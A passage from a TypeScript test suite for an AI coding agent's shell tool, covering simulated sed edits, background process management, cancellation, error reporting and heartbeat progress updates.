          mockAbortSignal,
        );

        expect(mockFileSystemService.readTextFile).not.toHaveBeenCalled();
        expect(mockFileHistoryService.trackEdit).not.toHaveBeenCalled();
        expect(mockFileSystemService.writeTextFile).not.toHaveBeenCalled();
        await vi.waitFor(() =>
          expect(mockShellExecutionService).toHaveBeenCalled(),
        );

        await expectShellDone(resultPromise);
      });

      it('applies a qualifying sed -i command without spawning a shell after preview', async () => {
        mockFileSystemService.readTextFile.mockResolvedValue(
          sedFile('foo foo\n'),
        );

        const result = await applySed("sed -i 's/foo/bar/g' file.txt");

        expect(mockShellExecutionService).not.toHaveBeenCalled();
        expect(mockDebugLogger.debug).toHaveBeenCalledWith(
          'executing simulated sed edit',
          { command: "sed -i 's/foo/bar/g' file.txt" },
        );
        expect(mockFileHistoryService.trackEdit).toHaveBeenCalledWith(
          expectedSedFilePath,
        );
        expect(mockFileSystemService.writeTextFile).toHaveBeenCalledWith(
          sedWrite('bar bar\n'),
        );
        expect(result.llmContent).toContain('sed edit applied');
      });

      it('does not write when a simulated sed edit makes no changes', async () => {
        mockFileSystemService.readTextFile.mockResolvedValue(sedFile());

        const result = await applySed("sed -i 's/bar/baz/' file.txt");

        expectSedSkipped();
        expect(result.llmContent).toContain('sed edit made no changes');
      });

      it('does not report a CRLF edit whose only effect is the carriage return', async () => {
        // `.$` consumes the `\r` under dotAll, but the write path restores CRLF,
        // so the bytes on disk would be identical to the original.
        mockFileSystemService.readTextFile.mockResolvedValue({
          content: 'abc\r\n',
          _meta: { ...sedMeta(), lineEnding: 'crlf' },
        });

        const result = await applySed("sed -i 's/.$//' file.txt");

        expectSedSkipped();
        expect(result.llmContent).toContain('sed edit made no changes');
      });

      it('still skips that CRLF edit when the file carries a BOM', async () => {
        // The read returns the content without the BOM, so the prediction has
        // to compare content strings or the BOM bytes make it unequal.
        mockFileSystemService.readTextFile.mockResolvedValue({
          content: 'abc\r\n',
          _meta: { ...sedMeta(), bom: true, lineEnding: 'crlf' },
        });

        const result = await applySed("sed -i 's/.$//' file.txt");

        expectSedSkipped();
        expect(result.llmContent).toContain('sed edit made no changes');
      });

      it('writes a CRLF edit whose bytes do change', async () => {
        mockFileSystemService.readTextFile.mockResolvedValue({
          content: 'foo\r\n',
          _meta: { ...sedMeta(), lineEnding: 'crlf' },
        });

        const result = await applySed("sed -i 's/foo/bar/' file.txt");

        expect(mockFileSystemService.writeTextFile).toHaveBeenCalledWith(
          expect.objectContaining({ content: 'bar\r\n' }),
        );
        expect(result.llmContent).toContain('sed edit applied');
      });

      it.each([
        { code: 'ENOENT', type: ToolErrorType.FILE_NOT_FOUND },
        { code: 'EACCES', type: ToolErrorType.READ_CONTENT_FAILURE },
      ])('maps sed execute read error $code', async ({ code, type }) => {
        mockFileSystemService.readTextFile
          .mockResolvedValueOnce(sedFile())
          .mockRejectedValueOnce(Object.assign(new Error(code), { code }));

        const result = await applySed();

        expect(mockShellExecutionService).not.toHaveBeenCalled();
        expect(mockFileSystemService.writeTextFile).not.toHaveBeenCalled();
        expect(result.error?.type).toBe(type);
      });

      it.each([
        { code: 'EACCES', type: ToolErrorType.PERMISSION_DENIED },
        { code: 'ENOSPC', type: ToolErrorType.NO_SPACE_LEFT },
        { code: 'EISDIR', type: ToolErrorType.TARGET_IS_DIRECTORY },
      ])('maps sed write error $code', async ({ code, type }) => {
        mockFileSystemService.readTextFile.mockResolvedValue(sedFile());
        mockFileSystemService.writeTextFile.mockRejectedValue(
          Object.assign(new Error(code), { code }),
        );

        const result = await applySed();

        expect(mockShellExecutionService).not.toHaveBeenCalled();
        expect(result.error?.type).toBe(type);
        expect(mockDebugLogger.warn).toHaveBeenCalledWith(
          expect.stringContaining(
            'sed edit write failed after file history backup was recorded',
          ),
        );
      });

      it('continues applying a simulated sed edit when file history tracking fails', async () => {
        mockFileSystemService.readTextFile.mockResolvedValue(sedFile());
        mockFileHistoryService.trackEdit.mockRejectedValue(
          new Error('backup failed'),
        );

        const result = await applySed();

        expect(mockShellExecutionService).not.toHaveBeenCalled();
        expect(mockDebugLogger.warn).toHaveBeenCalledWith(
          expect.stringContaining('file history trackEdit failed for sed edit'),
        );
        expect(mockFileSystemService.writeTextFile).toHaveBeenCalledWith(
          sedWrite('bar\n'),
        );
        expect(result.llmContent).toContain('sed edit applied');
      });

      it('logs non-fatal sed attribution and read-cache failures', async () => {
        mockFileSystemService.readTextFile.mockResolvedValue(sedFile());
        vi.spyOn(
          mockConfig.getCommitAttributionService(),
          'recordEdit',
        ).mockImplementation(() => {
          throw new Error('attribution failed');
        });
        vi.mocked(fs.statSync).mockReturnValue({} as fs.Stats);
        mockFileReadCache.recordWrite.mockImplementation(() => {
          throw new Error('cache failed');
        });

        const result = await applySed();

        expect(mockShellExecutionService).not.toHaveBeenCalled();
        expect(mockFileSystemService.writeTextFile).toHaveBeenCalled();
        for (const warning of [
          'commit attribution recordEdit failed for sed edit',
          'file read cache recordWrite failed for sed edit',
        ]) {
          expect(mockDebugLogger.warn).toHaveBeenCalledWith(
            expect.stringContaining(warning),
          );
        }
        expect(result.llmContent).toContain('sed edit applied');
      });

      it('applies confirmed inline modifications to a simulated sed edit', async () => {
        mockFileSystemService.readTextFile.mockResolvedValue(sedFile());
        const recordEditSpy = vi.spyOn(
          mockConfig.getCommitAttributionService(),
          'recordEdit',
        );

        const invocation = buildSed();
        await confirmWith(invocation, ToolConfirmationOutcome.ProceedOnce, {
          newContent: 'baz\n',
        });
        const result = await invocation.execute(mockAbortSignal);

        expectNotCalled(mockShellExecutionService, recordEditSpy);
        expect(mockFileSystemService.writeTextFile).toHaveBeenCalledWith(
          sedWrite('baz\n'),
        );
        expect(result.llmContent).toContain('sed edit applied');
      });

      it('does not write when sed execution is cancelled after reading', async () => {
        const abortController = new AbortController();
        mockFileSystemService.readTextFile
          .mockResolvedValueOnce(sedFile())
          .mockImplementationOnce(async () => {
            abortController.abort();
            return sedFile();
          });

        const invocation = buildSed();
        await confirmSedEdit(invocation, abortController.signal);
        const result = await invocation.execute(abortController.signal);

        expectSedSkipped();
        expect(result.llmContent).toContain('Command was cancelled');
      });

      it('awaits an in-flight sed write after cancellation starts', async () => {
        const abortController = new AbortController();
        let resolveWrite!: () => void;
        mockFileSystemService.readTextFile.mockResolvedValue(sedFile());
        mockFileSystemService.writeTextFile.mockReturnValue(
          new Promise((resolve) => {
            resolveWrite = () => resolve({});
          }),
        );

        const invocation = buildSed();
        await confirmSedEdit(invocation);

        const resultPromise = invocation.execute(abortController.signal);
        await vi.waitFor(() =>
          expect(mockFileSystemService.writeTextFile).toHaveBeenCalled(),
        );

        let settled = false;
        void resultPromise.then(() => {
          settled = true;
        });
        abortController.abort();
        await Promise.resolve();

        expect(settled).toBe(false);

        resolveWrite();
        const result = await resultPromise;

        expect(result.llmContent).toContain('sed edit applied');
      });

      it('rejects simulated sed edits when the file was not read first', async () => {
        mockFileReadCache.check.mockReturnValue({ state: 'unknown' });
        mockFileSystemService.readTextFile.mockResolvedValue(sedFile());

        const invocation = buildSed();

        await expect(
          invocation.getConfirmationDetails(mockAbortSignal),
        ).rejects.toMatchObject({
          errorType: ToolErrorType.EDIT_REQUIRES_PRIOR_READ,
        });
        const result = await invocation.execute(mockAbortSignal);

        expect(result.error?.type).toBe(ToolErrorType.EDIT_REQUIRES_PRIOR_READ);
        expect(mockShellExecutionService).not.toHaveBeenCalled();
        expect(mockFileSystemService.writeTextFile).not.toHaveBeenCalled();
      });

      it('reports timeout when a prepared sed edit times out before execution', async () => {
        mockFileSystemService.readTextFile.mockResolvedValue(sedFile());

        const invocation = buildSed(SED, { timeout: 5000 });
        await confirmSedEdit(invocation);

        stubAbortSignal(fakeSignal(true, { name: 'TimeoutError' }));
        const result = await invocation.execute(mockAbortSignal);

        expectSedSkipped();
        const message =
          'Command timed out after 5000ms before it could complete.';
        const text = `${message} There was no output before it timed out.`;
        expect(result.llmContent).toBe(text);
        expect(shellResultText(result.returnDisplay)).toBe(text);
        expect(result.error).toEqual({
          message,
          type: ToolErrorType.EXECUTION_TIMEOUT,
        });
      });

      it('switches approval mode when sed edit confirmation proceeds always', async () => {
        mockFileSystemService.readTextFile.mockResolvedValue(sedFile());

        await confirmWith(buildSed(), ToolConfirmationOutcome.ProceedAlways);

        expect(mockConfig.setApprovalMode).toHaveBeenCalledWith(
          ApprovalMode.AUTO_EDIT,
        );
      });

      it.each([
        [
          'falls back to shell execution for sed backup suffixes',
          "sed -i.bak 's/foo/bar/' file.txt",
        ],
        [
          'falls back to shell execution for env-prefixed shell wrappers',
          'LC_ALL=C bash -c "sed -i \'s/foo/bar/\' file.txt"',
        ],
        [
          'falls back to shell execution for env-prefixed unwrapped sed commands',
          `bash -c "LC_ALL=C sed -i 's/foo/bar/' file.txt"`,
        ],
      ])('%s', async (_title, command) => {
        const { resultPromise } = await previewExec(command);

        expect(mockFileSystemService.readTextFile).not.toHaveBeenCalled();
        expect(mockShellExecutionService).toHaveBeenCalled();

        await expectShellDone(resultPromise);
        expect(mockFileSystemService.writeTextFile).not.toHaveBeenCalled();
      });

      it('falls back to shell execution for background sed commands', async () => {
        const result = await buildSed(SED, { is_background: true }).execute(
          mockAbortSignal,
        );

        expect(mockFileSystemService.readTextFile).not.toHaveBeenCalled();
        expect(mockFileSystemService.writeTextFile).not.toHaveBeenCalled();
        expectSpawned("sed -i 's/foo/bar/' file.txt", {
          cwd: '/test/dir',
          background: true,
        });
        expectText(result.llmContent, ['Background shell started.', 'id: bg_']);
      });

      it('falls back to shell execution when sed preview cannot read the file', async () => {
        mockFileSystemService.readTextFile.mockRejectedValue(
          new Error('not text'),
        );

        const { details, resultPromise } = await previewExec();

        if (details.type !== 'exec') {
          throw new Error('expected exec confirmation');
        }
        expect(details.warnings).toContain(
          'Sed edit preview unavailable; showing raw shell command confirmation.',
        );
        expect(mockFileSystemService.readTextFile).toHaveBeenCalledTimes(1);
        expect(mockShellExecutionService).toHaveBeenCalled();

        await expectShellDone(resultPromise);
        expect(mockFileSystemService.writeTextFile).not.toHaveBeenCalled();
      });

      it('falls back to shell execution when the sed target is a symlink', async () => {
        vi.mocked(fs.lstatSync).mockReturnValue({
          isSymbolicLink: () => true,
        } as fs.Stats);

        const { resultPromise } = await previewExec();

        expect(mockFileSystemService.readTextFile).not.toHaveBeenCalled();
        expect(mockFileSystemService.writeTextFile).not.toHaveBeenCalled();
        expect(mockShellExecutionService).toHaveBeenCalled();

        await expectShellDone(resultPromise);
      });

      it('rejects when the file changed after the sed edit confirmation', async () => {
        mockFileSystemService.readTextFile
          .mockResolvedValueOnce(sedFile())
          .mockResolvedValueOnce(sedFile('baz\n'));

        const invocation = buildSed();
        await confirmWith(invocation);
        const result = await invocation.execute(mockAbortSignal);

        expectSedSkipped();
        expect(result.error?.type).toBe(ToolErrorType.FILE_CHANGED_SINCE_READ);
      });
    });

    it('runs background commands as managed pool entries (no & / pgrep wrap)', async () => {
      const result = await runBg('npm start');

      // Spawned unwrapped (no '&', no pgrep envelope), streaming so dev-server
      // / watcher output reaches the output file as it arrives.
      expectSpawned('npm start', { cwd: '/test/dir', background: true });
      expect(registry.register).toHaveBeenCalledTimes(1);
      const entry = registeredEntry();
      expect(entry.command).toBe('npm start');
      expect(entry.cwd).toBe('/test/dir');
      expect(entry.status).toBe('running');
      expect(entry.pid).toBe(12345);
      expect(typeof entry.shellId).toBe('string');
      expect(entry.outputPath).toContain('shell-');
      // Returns immediately with id + output path; the turn isn't blocked.
      expectText(result.llmContent, [entry.shellId, entry.outputPath]);
    });

    it('keeps Goal waiting instead of suggesting a plain reply', async () => {
      const permit = { goalId: 'g', revision: 1, turnId: 't' };
      const { llmContent } = await goalTurnContext.run(permit, () =>
        runBg('npm test'),
      );
      const waiting = `update_goal with status="waiting", task_id="${registeredEntry().shellId}"`;
      const hints = [waiting, 'Background tasks dialog'];
      expectText(llmContent, hints, ['end your turn']);
    });
    it('settles a background entry as completed when the process exits cleanly', async () => {
      const entry = await runBgToExit('true');

      expect(registry.complete).toHaveBeenCalledWith(
        entry.shellId,
        0,
        expect.any(Number),
      );
      expectNotCalled(registry.fail, registry.cancel);
    });

    it('settles a background entry as failed when ShellExecutionService reports error', async () => {
      const entry = await runBgToExit('no-such-command', {
        exitCode: null,
        error: new Error('spawn ENOENT'),
      });

      expect(registry.fail).toHaveBeenCalledWith(
        entry.shellId,
        'spawn ENOENT',
        expect.any(Number),
        { exitCode: null, signal: null },
      );
      expect(registry.complete).not.toHaveBeenCalled();
    });

    it('settles a background entry as failed on non-zero exit code (no error object)', async () => {
      // A clean non-zero exit (no error, no signal) was once bucketed as
      // `completed`, misreporting a failed `npm test` / `false` as success.
      const entry = await runBgToExit('false', { exitCode: 1 });

      expect(registry.fail).toHaveBeenCalledWith(
        entry.shellId,
        expect.stringContaining('exited with code 1'),
        expect.any(Number),
        { exitCode: 1, signal: null },
      );
      expect(registry.complete).not.toHaveBeenCalled();
    });

    describe('background settle waits for the output stream flush', () => {
      // `stream.end()` is async: transitioning before 'finish' shows consumers
      // (and the status sidecar) a terminal status while trailing output is
      // not yet on disk. These streams fire events only when the test says so.
      const makeDeferredStream = () => {
        const handlers = new Map<string, Array<() => void>>();
        return {
          write: vi.fn(),
          end: vi.fn(),
          on: vi.fn(),
          once: vi.fn((event: string, handler: () => void) => {
            const list = handlers.get(event) ?? [];
            list.push(handler);
            handlers.set(event, list);
          }),
          emit: (event: string) => {
            const list = handlers.get(event) ?? [];
            handlers.set(event, []);
            for (const h of list) h();
          },
        };
      };

      const startBackgroundAndExit = async (
        deferred: { end: Mock },
        { expectFlushRequested = true } = {},
      ): Promise<{ shellId: string }> => {
        vi.mocked(fs.createWriteStream).mockReturnValueOnce(
          deferred as unknown as fs.WriteStream,
        );
        const entry = await runBgToExit('true');
        if (expectFlushRequested) {
          // The stream has been asked to flush…
          expect(deferred.end).toHaveBeenCalledTimes(1);
        }
        return { shellId: entry.shellId };
      };

      const expectCompletedOnce = (shellId: string) => {
        expect(registry.complete).toHaveBeenCalledTimes(1);
        expect(registry.complete).toHaveBeenCalledWith(
          shellId,
          0,
          expect.any(Number),
        );
      };

      it('holds the registry transition until the stream finish event', async () => {
        const deferred = makeDeferredStream();
        const { shellId } = await startBackgroundAndExit(deferred);

        // …but the registry must NOT transition before the flush completes:
        // this is the truncated-log window.
        expect(registry.complete).not.toHaveBeenCalled();

        deferred.emit('finish');
        expectCompletedOnce(shellId);

        // The still-armed 'error' listener firing later must not re-transition.
        // (A second 'finish' would be vacuous: `once` drained its handler.)
        deferred.emit('error');
        expect(registry.complete).toHaveBeenCalledTimes(1);
      });

      it('still transitions when the stream errors instead of finishing', async () => {
        // A dead stream (EIO / ENOSPC racing `.end()`) must not strand the
        // entry as running: the flush is best-effort, the transition mandatory.
        const deferred = makeDeferredStream();
        const { shellId } = await startBackgroundAndExit(deferred);
        expect(registry.complete).not.toHaveBeenCalled();

        deferred.emit('error');
        expectCompletedOnce(shellId);
      });

      it('transitions after the flush timeout when the stream never settles', async () => {
        // A wedged fd (stuck mid-flush on an unresponsive filesystem) never
        // fires 'finish'/'error'; the 10s timer is the backstop. Only timer
        // functions are faked so the helper's setImmediate flush stays real.
        fakeTimers({ toFake: ['setTimeout', 'clearTimeout'] });
        const deferred = makeDeferredStream();
        const { shellId } = await startBackgroundAndExit(deferred);
        expect(registry.complete).not.toHaveBeenCalled();

        await vi.advanceTimersByTimeAsync(10_000);
        expectCompletedOnce(shellId);

        // The finish landing after the timeout must not double-fire.
        deferred.emit('finish');
        expect(registry.complete).toHaveBeenCalledTimes(1);
      });

      it('settles immediately when the stream was already destroyed by a write error', async () => {
        // autoDestroy: an earlier EIO/ENOSPC write error destroyed the stream;
        // `.end()` is a silent no-op and no event fires, so waiting would stall
        // the transition (and /tasks, sidecar readers) for the full timeout.
        const deferred = { ...makeDeferredStream(), destroyed: true };
        const { shellId } = await startBackgroundAndExit(deferred, {
          expectFlushRequested: false,
        });

        expectCompletedOnce(shellId);
        // The dead stream is not asked to flush at all.
        expect(deferred.end).not.toHaveBeenCalled();
      });

      it('settles immediately when the stream has already finished flushing', async () => {
        // writableFinished: every byte reached the fd and 'finish' already
        // fired. (Not writableEnded: that is already true mid-flush, the very
        // window these tests protect.)
        const deferred = { ...makeDeferredStream(), writableFinished: true };
        const { shellId } = await startBackgroundAndExit(deferred, {
          expectFlushRequested: false,
        });

        expectCompletedOnce(shellId);
        expect(deferred.end).not.toHaveBeenCalled();
      });

      it('still waits when the stream has ended but not yet finished flushing', async () => {
        // writableEnded flips on `.end()` while bytes can still sit in the
        // libuv queue; settling here is exactly the truncation window.
        const deferred = {
          ...makeDeferredStream(),
          writableEnded: true,
          writableFinished: false,
        };
        const { shellId } = await startBackgroundAndExit(deferred);

        // Mid-flush: the transition is still held…
        expect(registry.complete).not.toHaveBeenCalled();

        // …until the flush actually completes.
        deferred.emit('finish');
        expectCompletedOnce(shellId);
      });

      it('disarms the flush timer when stream.end() throws synchronously', async () => {
        // The catch path settles immediately but must also clear the armed
        // timer, or 10s later it logs a misleading flush-timeout warning.
        fakeTimers({ toFake: ['setTimeout', 'clearTimeout'] });
        const deferred = makeDeferredStream();
        deferred.end.mockImplementation(() => {
          throw new Error('EBADF: bad file descriptor, close');
        });
        const { shellId } = await startBackgroundAndExit(deferred);

        // Settled via the catch path, immediately.
        expectCompletedOnce(shellId);
        expect(mockDebugLogger.warn).toHaveBeenCalledWith(
          expect.stringContaining('closing output stream on settle threw'),
        );

        // The timer is gone: advancing past the timeout fires and logs nothing.
        await vi.advanceTimersByTimeAsync(10_000);
        expect(registry.complete).toHaveBeenCalledTimes(1);
        expect(mockDebugLogger.warn).not.toHaveBeenCalledWith(
          expect.stringContaining('flush timed out'),
        );
      });
    });

    it.each([
      [
        'rejects a bare trailing & in managed background mode',
        'node server.js &',
      ],
      [
        'rejects wrapped bash commands whose stripped payload ends with bare &',
        'bash -c "node server.js &"',
      ],
      [
        'rejects wrapped sh commands whose stripped payload ends with bare &',
        "sh -c 'npm run dev &'",
      ],
    ])('%s', async (_title, command) => {
      expect(() => build(command, { is_background: true })).toThrow(
        'Background shell commands must not end with a bare "&". Remove the trailing "&" and rely on is_background: true instead.',
      );
      expect(mockShellExecutionService).not.toHaveBeenCalled();
    });

    it('keeps pre-existing comment trimming behavior for managed background validation', async () => {
      const invocation = build('echo ok # note\nsleep 5 &', {
        is_background: true,
      });

      expect(invocation).toBeDefined();
    });

    it.each([
      [
        'preserves a trailing && (logical AND would be syntactically broken otherwise)',
        'npm run dev &&',
      ],
      ['preserves an escaped trailing \\& (literal &)', 'echo foo \\&'],
      ['preserves quoted trailing ampersands', `printf '&'`],
      [
        'preserves ampersands inside double-quoted script arguments',
        `node -e "console.log('&')"`,
      ],
      [
        'preserves ampersands inside command substitutions',
        `echo $(printf '&')`,
      ],
      [
        'preserves shell wrapper environment and flags during background execution',
        `FOO=bar bash -e -c 'echo "$FOO"; sleep 10'`,
      ],
    ])('%s', async (_title, command) => {
      await runBg(command);
      expectSpawned(command, { background: true });
    });

    it('does not forward the turn signal into the background shell', async () => {
      // Cancelling the turn must not kill an intentionally backgrounded dev
      // server / watcher: the service gets the entry's own controller.
      const turnAc = new AbortController();
      await build('npm run dev', { is_background: true }).execute(
        turnAc.signal,
      );
      const passedSignal = mockShellExecutionService.mock.calls[0][3];
      expect(passedSignal).not.toBe(turnAc.signal);
      turnAc.abort();
      expect(passedSignal.aborted).toBe(false);
    });

    it('forwards description and toolUseId from setCallId into direct background registration', async () => {
      const invocation = build('npm run watch', {
        is_background: true,
        description: '  Capture review-pr completion (stage 1)  ',
      });
      (invocation as ShellToolInvocation).setCallId('call_bg_direct');
      await invocation.execute(mockAbortSignal);

      expect(registeredEntry()).toMatchObject({
        description: 'Capture review-pr completion (stage 1)',
        toolUseId: 'call_bg_direct',
      });
    });

    it('should not add ampersand when is_background is false', async () => {
      await runFg('npm test', { pid: 54321 });

      // Foreground commands should not be wrapped with pgrep
      expectSpawned('npm test');
    });

    it('marks a user-cancelled command as interrupted before completion', async () => {
      const result = await runFg('npm test', {
        output: 'start',
        exitCode: null,
        signal: 15,
        aborted: true,
      });

      // The tool returns (rather than throws), so the scheduler needs this
      // signal to avoid reporting a killed command as already completed.
      expect(result.interruptedBeforeCompletion).toBe(true);
      expect(String(result.llmContent)).toContain(
        'Command was cancelled by user before it could complete.',
      );
      // What already ran is part of the interrupted account, not a detail the
      // cancellation may drop.
      expect(String(result.llmContent)).toContain(
        'Below is the output before it was cancelled:\nstart',
      );
    });

    it('does not mark a completed command as interrupted', async () => {
      const result = await runFg('npm test', { output: 'done', exitCode: 0 });

      expect(result.interruptedBeforeCompletion).toBeUndefined();
    });

    it('identifies a rewritten command that started before cancellation', async () => {
      const command = 'npm run check';
      const invocation = build(command) as ShellToolInvocation;
      const result = await settle(
        invocation.execute(
          mockAbortSignal,
          undefined,
          undefined,
          undefined,
          undefined,
          undefined,
          undefined,
          { originalCommand: 'npm test' },
        ),
        { output: 'start', exitCode: null, signal: 15, aborted: true },
      );

      expectText(
        result.llmContent,
        [
          `Executed Command: ${JSON.stringify(command)}`,
          'Command was cancelled by user before it could complete.',
          'Below is the output before it was cancelled:\nstart',
        ],
        ['npm test'],
      );
      expect(result.interruptedBeforeCompletion).toBe(true);
    });

    it('preserves shell wrapper environment and flags during foreground execution', async () => {
      const command = `FOO=bar bash -e -c 'echo "$FOO"; false; echo bad'`;
      await runFg(command);

      expectSpawned(command);
    });

    it('should use the provided directory as cwd', async () => {
      (mockConfig.getWorkspaceContext as Mock).mockReturnValue(
        createMockWorkspaceContext('/test/dir'),
      );
      await runFg('ls', {}, { directory: '/test/dir/subdir' });

      // Foreground commands should not be wrapped with pgrep
      expectSpawned('ls', { cwd: '/test/dir/subdir' });
    });

    it('should not wrap command on windows', async () => {
      vi.mocked(os.platform).mockReturnValue('win32');
      await runFg('dir', { output: '' });
      expectSpawned('dir', { cwd: '/test/dir' });
    });

    it('asks the model to record deliverable files after a successful command', async () => {
      const result = await runFg('python rewrite.py', {
        output: 'wrote orders.csv',
        exitCode: 0,
      });

      expect(result.llmContent).toContain('call record_artifact');
      expect(result.llmContent).toContain('workspacePath');
      expect(result.returnDisplay).toMatchObject({
        text: 'wrote orders.csv',
      });
      expect(
        (result.returnDisplay as { text?: string }).text ?? '',
      ).not.toContain('record_artifact');
    });

    it('does not ask for record_artifact when recording is disabled', async () => {
      vi.mocked(mockConfig.isRecordArtifactEnabled).mockReturnValue(false);

      const result = await runFg('python rewrite.py', {
        output: 'wrote orders.csv',
        exitCode: 0,
      });

      expect(String(result.llmContent)).not.toContain('record_artifact');
    });

    it('does not ask for record_artifact after a read-only command', async () => {
      const result = await runFg('ls', { output: 'orders.csv', exitCode: 0 });

      expect(String(result.llmContent)).not.toContain('record_artifact');
    });

    it('does not ask for record_artifact when the command exits non-zero', async () => {
      const result = await runFg('python rewrite.py', {
        exitCode: 2,
        output: 'err',
      });

      expect(result.error?.message ?? '').not.toContain('record_artifact');
    });

    it('does not ask for record_artifact when the command fails', async () => {
      const result = await runFg('python rewrite.py', {
        error: new Error('boom'),
        exitCode: 1,
        output: 'err',
      });

      expect(result.error?.message ?? '').not.toContain('record_artifact');
      expect(String(result.llmContent)).not.toContain('record_artifact');
    });

    it('should format error messages correctly', async () => {
      const error = new Error('wrapped command failed');
      const result = await runFg('user-command', {
        error,
        exitCode: 1,
        output: 'err',
      });
      expectText(
        result.llmContent,
        ['Execution Error: wrapped command failed'],
        ['pgrep'],
      );
    });

    it('labels the output as combined streams apart from the execution error', async () => {
      const result = await runFg('node probe.cjs', {
        output: 'EXPECTED_FAILURE',
        exitCode: 7,
      });

      expect(result.llmContent).toBe(
        [
          'Directory: (root)',
          'Output (stdout and stderr combined): EXPECTED_FAILURE',
          'Execution Error: (none)',
          'Exit Code: 7',
          'Signal: (none)',
          'Process Group PGID: 12345',
        ].join('\n'),
      );
      expect(result.error?.message).toBe(result.llmContent);
    });

    it('does not spend the output budget on a long foreground command', async () => {
      const command = `node probe.cjs ${'x'.repeat(1000)}`;
      setExplicitThreshold(250);
      const result = await runFg(command, { output: 'short output' });

      expectText(
        result.llmContent,
        ['Output (stdout and stderr combined): short output', 'Exit Code: 0'],
        [command, 'truncated'],
      );
      expect(result.persistedOutputFiles).toBeUndefined();
      expect(shellResultText(result.returnDisplay)).toBe('short output');
    });

    it('keeps the command in the debug display only', async () => {
      vi.mocked(mockConfig.getDebugMode).mockReturnValue(true);
      const command = 'pwd';
      const result = await runFg(command, { output: 'probe output' });

      expect(result.llmContent).not.toContain(command);
      expect(shellResultText(result.returnDisplay)).toBe(
        `Command: ${command}\n${result.llmContent}`,
      );
    });

    it('should return a SHELL_EXECUTE_ERROR for a command failure', async () => {
      const error = new Error('command failed');
      const result = await runFg('user-command', { error, exitCode: 1 });

      expect(result.error).toBeDefined();
      expect(result.error?.type).toBe(ToolErrorType.SHELL_EXECUTE_ERROR);
      expect(result.error?.message).toBe('command failed');
    });

    it('keeps bounded captured output in the model-facing QWEN_PTY_WRITE_LIMIT failure', async () => {
      const code = 'QWEN_PTY_WRITE_LIMIT';
      const result = await runFg('user-command', {
        error: Object.assign(new Error('resource limit reached'), { code }),
        exitCode: null,
        signal: null,
        output: 'captured-output-marker',
      });
      expect(result.error?.type).toBe(ToolErrorType.SHELL_EXECUTE_ERROR);
      expect(result.error?.message).toContain('captured-output-marker');
      expect(result.error?.message).toBe(result.llmContent);
    });

    it('should throw an error for invalid parameters', async () => {
      expect(() => build('')).toThrow('Command cannot be empty.');
    });

    it('should throw an error for invalid directory', async () => {
      expect(() => build('ls', { directory: 'nonexistent' })).toThrow(
        'Directory must be an absolute path.',
      );
    });

    describe('Silent-command heartbeat', () => {
      let updateOutputMock: Mock;
      beforeEach(() => {
        vi.useFakeTimers({
          toFake: [
            'Date',
            'performance',
            'setTimeout',
            'clearTimeout',
            'setInterval',
            'clearInterval',
          ],
        });
        updateOutputMock = vi.fn();
      });
      afterEach(() => {
        vi.useRealTimers();
      });

      const start = (command: string, params: Partial<ShellToolParams> = {}) =>
        build(command, params).execute(mockAbortSignal, updateOutputMock);

      const heartbeats = () =>
        updateOutputMock.mock.calls
          .map(([arg]) => arg)
          .filter(
            (arg) =>
              typeof arg === 'object' &&
              arg !== null &&
              (arg as { type?: string }).type === 'shell_progress',
          );

      it('emits a heartbeat per silent interval with elapsed and effective timeout', async () => {
        const promise = start('quiet-soak-test');
        // Let execute() reach the post-spawn heartbeat setup.
        await vi.advanceTimersByTimeAsync(0);

        await vi.advanceTimersByTimeAsync(10_000);
        expect(heartbeats()).toHaveLength(1);
        await vi.advanceTimersByTimeAsync(10_000);
        expect(heartbeats()).toHaveLength(2);

        const [first, second] = heartbeats() as Array<Record<string, unknown>>;
        expect(first).toMatchObject({
          type: 'shell_progress',
          elapsedMs: 10_000,
          timeoutMs: 120_000,
        });
        // No output yet → no lastOutputAgeMs, no stats.
        expect(first).not.toHaveProperty('lastOutputAgeMs');
        expect(first).not.toHaveProperty('totalLines');
        expect(first).not.toHaveProperty('totalBytes');
        expect(second['elapsedMs']).toBe(20_000);

        await settle(promise);
      });

      it('stays silent while output keeps the display fresh', async () => {
        const promise = start('npm test');
        await vi.advanceTimersByTimeAsync(0);

        for (let i = 0; i < 4; i++) {
          await vi.advanceTimersByTimeAsync(5_000);
          mockShellOutputCallback({ type: 'data', chunk: `line ${i}` });
        }

        expect(heartbeats()).toHaveLength(0);

        await settle(promise);
      });

      it('reports lastOutputAgeMs once output has been seen', async () => {
        const promise = start('npm test');
        await vi.advanceTimersByTimeAsync(0);

        mockShellOutputCallback({ type: 'data', chunk: 'starting...' });
        await vi.advanceTimersByTimeAsync(20_000);

        const beats = heartbeats() as Array<Record<string, unknown>>;
        expect(beats.length).toBeGreaterThan(0);
        expect(beats.at(-1)!['lastOutputAgeMs']).toBe(20_000);

        await settle(promise);
      });

      it('is disabled by heartbeatIntervalMs: 0', async () => {
        (mockConfig.getShellHeartbeatIntervalMs as Mock).mockReturnValue(0);
        const promise = start('quiet-soak-test');
        await vi.advanceTimersByTimeAsync(30_000);

        expect(heartbeats()).toHaveLength(0);

        await settle(promise);
      });

      it('honours a configured interval', async () => {
        (mockConfig.getShellHeartbeatIntervalMs as Mock).mockReturnValue(5_000);
        const promise = start('quiet-soak-test');
        await vi.advanceTimersByTimeAsync(0);

        await vi.advanceTimersByTimeAsync(5_000);
        expect(heartbeats()).toHaveLength(1);

        await settle(promise);
      });

      it('stops on abort before the process settles', async () => {
        const abortController = new AbortController();
        const promise = build('quiet-soak-test').execute(
          abortController.signal,
          updateOutputMock,
        );
        await vi.advanceTimersByTimeAsync(10_000);
        expect(heartbeats()).toHaveLength(1);

        abortController.abort();
        await vi.advanceTimersByTimeAsync(30_000);
        expect(heartbeats()).toHaveLength(1);

        await settle(promise, { exitCode: null, signal: 15, aborted: true });
      });

      it('stops once the command settles', async () => {
        const promise = start('quiet-soak-test');
        await vi.advanceTimersByTimeAsync(10_000);
        expect(heartbeats()).toHaveLength(1);

        await settle(promise);

        await vi.advanceTimersByTimeAsync(30_000);
        expect(heartbeats()).toHaveLength(1);
      });

      it('carries output stats on the AnsiOutput path', async () => {
        const promise = start('ansi-soak-test');
        await vi.advanceTimersByTimeAsync(0);

        mockShellOutputCallback({ type: 'data', chunk: ansiChunk('hello') });
        await vi.advanceTimersByTimeAsync(20_000);

        const beats = heartbeats() as Array<Record<string, unknown>>;
        expect(beats.length).toBeGreaterThan(0);
        expect(beats.at(-1)).toMatchObject({
          totalLines: 1,
          totalBytes: 5,
        });

        await settle(promise);
      });
    });

    describe('Streaming to `updateOutput`', () => {
      let updateOutputMock: Mock;
      beforeEach(() => {
